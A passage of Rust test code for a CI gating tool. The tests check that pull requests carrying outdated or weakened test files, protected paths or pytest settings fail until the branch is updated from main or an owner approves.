fn a_test_or_protected_file_must_be_the_one_on_main() {
    for kind in KINDS {
        let yml = format!("protected: [\"deploy/**\"]\n{}", org_yml(kind));
        for file in ["src/a.test.ts", "deploy/run.sh", ci_path(kind)] {
            let case = format!("{kind:?} {file}");
            let mut w = world_with(kind, &yml);
            let newer = format!("# strict\n{}", weak_ci(kind));
            on_main(&mut w, &[(file, &newer)]);
            submit_pass(&w, &yml);
            assert_eq!(w.state(), Posted::Failed, "{case}");
            let detail = w.detail();
            assert!(detail.contains("Update this branch"), "{case}: {detail}");
            assert!(detail.contains(file), "{case}: {detail}");
            assert!(detail.contains("git merge origin/main"), "{case}: {detail}");
            // No owner has seen what is missing.
            owner_approves(&w, 1);
            assert_eq!(w.state(), Posted::Failed, "{case}");
            assert!(w.detail().contains("Update this branch"), "{case}");
            update_branch(&mut w);
            submit_pass(&w, &yml);
            assert_eq!(w.state(), Posted::Passed, "{case}: {}", w.detail());
        }
    }
}

/// A small edit of the old version doesn't make it the PR's own.
#[test]
fn an_edit_of_an_old_test_does_not_hide_that_it_is_old() {
    for kind in KINDS {
        let mut w = world(kind);
        w.commit_below(&[("src/a.test.ts", "1\n2\n3\n4\n5\n6\nweak\n")]);
        on_main(&mut w, &[("src/a.test.ts", "1\n2\n3\n4\n5\n6\nstrict\n")]);
        write(
            &w.work,
            "src/a.test.ts",
            "// mine\n1\n2\n3\n4\n5\n6\nweak\n",
        );
        push(&mut w);
        submit_pass(&w, &org_yml(kind));
        assert_eq!(w.state(), Posted::Failed, "{kind:?}");
        let detail = w.detail();
        assert!(detail.contains("Update this branch"), "{kind:?}: {detail}");
        update_branch(&mut w);
        submit_pass(&w, &org_yml(kind));
        assert_eq!(w.state(), Posted::Passed, "{kind:?}: {}", w.detail());
    }
}

#[test]
fn other_changes_on_main_ask_for_nothing() {
    let text = |name: &str| format!("[project]\nname = \"{name}\"\n");
    for kind in KINDS {
        let mut w = world(kind);
        w.commit_below(&[("pyproject.toml", &text("a")), ("src/a.test.ts", "old\n")]);
        let same = "new\n";
        on_main(
            &mut w,
            &[
                ("src/lib.ts", "x"),
                ("pyproject.toml", &text("b")),
                ("src/a.test.ts", same),
            ],
        );
        // The same change was made here too.
        write(&w.work, "src/a.test.ts", same);
        push(&mut w);
        submit_pass(&w, &org_yml(kind));
        assert_eq!(w.state(), Posted::Passed, "{kind:?}: {}", w.detail());
    }
}

#[test]
fn a_protected_section_must_be_the_one_on_main() {
    let text = |args: &str| format!("[tool.pytest.ini_options]\naddopts = \"{args}\"\n");
    for kind in KINDS {
        let mut w = world(kind);
        w.commit_below(&[("pyproject.toml", &text("-k nothing"))]);
        on_main(&mut w, &[("pyproject.toml", &text("-q"))]);
        submit_pass(&w, &org_yml(kind));
        assert_eq!(w.state(), Posted::Failed, "{kind:?}");
        let detail = w.detail();
        assert!(detail.contains("Update this branch"), "{kind:?}: {detail}");
    }
}

#[test]
fn a_list_of_main_that_may_be_cut_off_needs_an_owner() {
    for kind in KINDS {
        let mut w = world(kind);
        git(&w.work, &["checkout", "-q", "main"]);
        for i in 0..301 {
            write(&w.work, &format!("many/{i}.txt"), "x");
        }
        on_main(&mut w, &[("last.txt", "x")]);
        submit_pass(&w, &org_yml(kind));
        assert_eq!(w.state(), Posted::Failed, "{kind:?}");
        let said = format!("more files changed than {} lists", kind.name());
        assert!(w.detail().contains(&said), "{kind:?}: {}", w.detail());
        owner_approves(&w, 1);
        assert_eq!(w.state(), Posted::Passed, "{kind:?}: {}", w.detail());
    }
}

/// The push itself is an event about a commit without a PR.
#[test]
fn a_push_to_main_judges_the_waiting_prs_again() {
    for kind in KINDS {
        let mut w = world(kind);
        on_main(&mut w, &[(".preci.yml", "version: 1\norg: [broken\n")]);
        submit_pass(&w, &org_yml(kind));
        assert_eq!(w.state(), Posted::Failed, "{kind:?}");
        on_main(&mut w, &[(".preci.yml", &template().preci_yml)]);
        let pushed = git(&w.work, &["rev-parse", "main"]);
        w.pass_time(600);
        evaluate(&w.app, &w.place.repo, &pushed).unwrap();
        w.app.jobs.run_due(&w.app).unwrap();
        let shown = w.place.shown(&w.head).unwrap();
        assert_eq!(shown.state, Posted::Passed, "{kind:?}: {}", w.detail());
        // Another event about the same commit asks for nothing more.
        let before = w.place.requests();
        evaluate(&w.app, &w.place.repo, &pushed).unwrap();
        w.app.jobs.run_due(&w.app).unwrap();
        assert!(w.place.requests() - before < 8, "{kind:?}");
    }
}
